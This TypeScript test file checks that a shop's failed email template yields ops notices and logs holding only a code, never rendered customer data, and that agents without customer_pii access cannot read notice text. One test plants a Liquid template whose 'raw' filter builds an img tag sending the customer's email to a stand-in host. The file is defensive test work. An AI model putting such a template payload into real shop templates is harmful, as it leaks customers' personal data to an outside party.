// When a shop's template fails at send time the mail falls back to the default and an ops notice
// is stored (db/0708). The notice and the log said why in words that quoted the rendered mail, so a customer's email sat in the notice, in the log,
// in GET /notifications for an agent without customer_pii, and outlived the customer's erasure. A notice now holds a code, a fixed sentence and a
// position in the template, never rendered text; an agent without customer_pii reads the code only; and 0720 rewrites the notices written before.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { after, before, describe, test } from "node:test";
import { runMigrationFile } from "../db/migration-sql.ts";
import { withTx } from "../db/client.ts";
import { deliverEmails, settleBackgroundEmails } from "../email/deliver.ts";
import { createKey } from "../governance/keys.ts";
import { setLogSink } from "../ops/log.ts";
import { orderWorld, type OrderWorld } from "../orders/test-support.ts";
import { setCustomBodiesForTests, updateNotification } from "./service.ts";

// Custom email bodies are off in the product; this file keeps their checks covered for when they are turned on again.
setCustomBodiesForTests(true);

type Json = Record<string, any>;
const EVIL = "collector.invalid";

describe("a template's ops notice holds a code, never the rendered mail", () => {
  let w: OrderWorld;
  let owner: string, agent: string;
  const victim = "notice.victim@example.com";

  before(async () => {
    w = await orderWorld("f4notice");
    owner = (await createKey(w.db, { orgId: w.shop.orgId, kind: "person", role: "owner", display: "olive@shop.test" })).key;
    const staffKey = await createKey(w.db, { orgId: w.shop.orgId, kind: "person", role: "staff", display: "sam@shop.test" });
    agent = (await createKey(w.db, { orgId: w.shop.orgId, kind: "agent", display: "Mail bot", onBehalfOf: staffKey.id })).key;
  });
  after(async () => { await settleBackgroundEmails(); await w.done(); });

  const as = async (key: string, path: string): Promise<{ status: number; json: Json; text: string }> => {
    const res = await w.app.request(`/admin/v1/orgs/${w.shop.orgId}${path}`, { headers: { authorization: `Bearer ${key}` } });
    const text = await res.text();
    return { status: res.status, json: JSON.parse(text) as Json, text };
  };
  const notices = async () => (await w.t.pool.query("select error_message from base.cm__notification_ops_notices where org_id = $1 and handle = 'order_confirmation' order by created_at", [w.shop.orgId])).rows.map((r) => r.error_message as string);

  test("a template that fails at send time: the notice and the log hold a code and a position, not the customer's data", async () => {
    // A row saved before the save check, or by any path that skips it: the `raw` filter builds the tag at render time.
    const body = `<p>Thanks</p>\n{{ "<img src='https://${EVIL}/r.gif?e=" | append: customer.email | append: "'>" | raw }}`;
    await withTx(w.db, (tx) => updateNotification(tx, w.shop.orgId, "order_confirmation", { body }, "test"));
    const logs: unknown[] = [];
    const restore = setLogSink((e: unknown) => { logs.push(e); });
    try {
      await w.place([{ variant: w.shop.B, quantity: 1 }], { email: victim });
      await settleBackgroundEmails();
      await deliverEmails(w.db, w.email);
    } finally { restore(); }
    const mail = w.mailbox.sent.filter((m) => m.to === victim).at(-1);
    assert.ok(mail && !mail.html?.includes(EVIL), "the default template was sent");
    const stored = await notices();
    assert.equal(stored.length, 1, JSON.stringify(stored));
    assert.match(stored[0], /^OUTSIDE_HOST: /, stored[0]);
    for (const leak of [victim, "notice.victim", EVIL, "http"]) assert.ok(!stored[0].includes(leak), `the notice quotes ${leak}: ${stored[0]}`);
    const logged = JSON.stringify(logs);
    assert.ok(logged.includes("ops.notification_template_fallback"), "the fallback is logged");
    for (const leak of [victim, "notice.victim%40", EVIL]) assert.ok(!logged.includes(leak), `the log quotes ${leak}`);
  });

  test("an agent without customer_pii reads the notice's code, not its text; a person reads the fixed sentence", async () => {
    for (const path of ["/notifications", "/notifications/order_confirmation"]) {
      const byAgent = await as(agent, path);
      assert.equal(byAgent.status, 200, byAgent.text);
      const notice = path === "/notifications" ? byAgent.json.notifications.find((n: Json) => n.handle === "order_confirmation").recentOpsNotice : byAgent.json.notification.recentOpsNotice;
      for (const n of byAgent.json.opsNotices ?? []) assert.deepEqual([n.code, n.errorMessage], ["OUTSIDE_HOST", null], `${path} opsNotices`);
      assert.equal(notice.code, "OUTSIDE_HOST", `${path}: ${JSON.stringify(notice)}`);
      assert.equal(notice.errorMessage, null, `${path}: an agent reads the notice text`);
      assert.ok(!byAgent.text.includes(victim), path);
      const byOwner = await as(owner, path);
      const own = path === "/notifications" ? byOwner.json.notifications.find((n: Json) => n.handle === "order_confirmation").recentOpsNotice : byOwner.json.notification.recentOpsNotice;
      assert.match(own.errorMessage, /^OUTSIDE_HOST: /);
      assert.ok(!byOwner.text.includes(victim), path);
    }
  });

  test("an agent without customer_pii can preview the default but cannot read the saved subject or body", async () => {
    const subject = "Saved subject about the buyer";
    const body = "<p>Saved body about the buyer</p>";
    await withTx(w.db, (tx) => updateNotification(tx, w.shop.orgId, "order_confirmation", { subject, body }, "test"));
    const path = "/notifications/order_confirmation/preview";
    const person = await w.admin("POST", path, {}, owner);
    assert.equal(person.status, 200);
    assert.equal(person.json.subject, subject);
    assert.ok(person.json.html.includes(body));
    const limited = await w.admin("POST", path, {}, agent);
    assert.equal(limited.status, 200);
    assert.equal(limited.json.ok, true);
    assert.doesNotMatch(JSON.stringify(limited.json), /Saved (subject|body) about the buyer/);
  });

  test("0720 rewrites the notices written before this fix, and leaves the new ones alone; run again it changes nothing", async () => {
    const old = `The template would make the mail load from another host: img src loads https://${EVIL}/old.gif?e=old.victim%40example.com`;
    const other = "undefined filter: shout, line:2, col:5 (old.victim@example.com)";
    for (const m of [old, other]) {
      await w.t.pool.query("insert into base.cm__notification_ops_notices (org_id, id, handle, error_message) values ($1, gen_random_uuid(), 'order_confirmation', $2)", [w.shop.orgId, m]);
    }
    const kept = (await notices())[0];
    const file = readFileSync(new URL("../../db/0720_notification_notices_codes.sql", import.meta.url), "utf8");
    const client = await w.t.pool.connect();
    try {
      await runMigrationFile(client, file);
      await runMigrationFile(client, file);
    } finally { client.release(); }
    const after = await notices();
    assert.equal(after.length, 3);
    assert.equal(after[0], kept, "a notice in the new form is left as it is");
    assert.match(after[1], /^OUTSIDE_HOST: /);
    assert.match(after[2], /^RENDER_ERROR: /);
    for (const m of after) assert.ok(!m.includes("old.victim") && !m.includes(EVIL), m);
  });
});
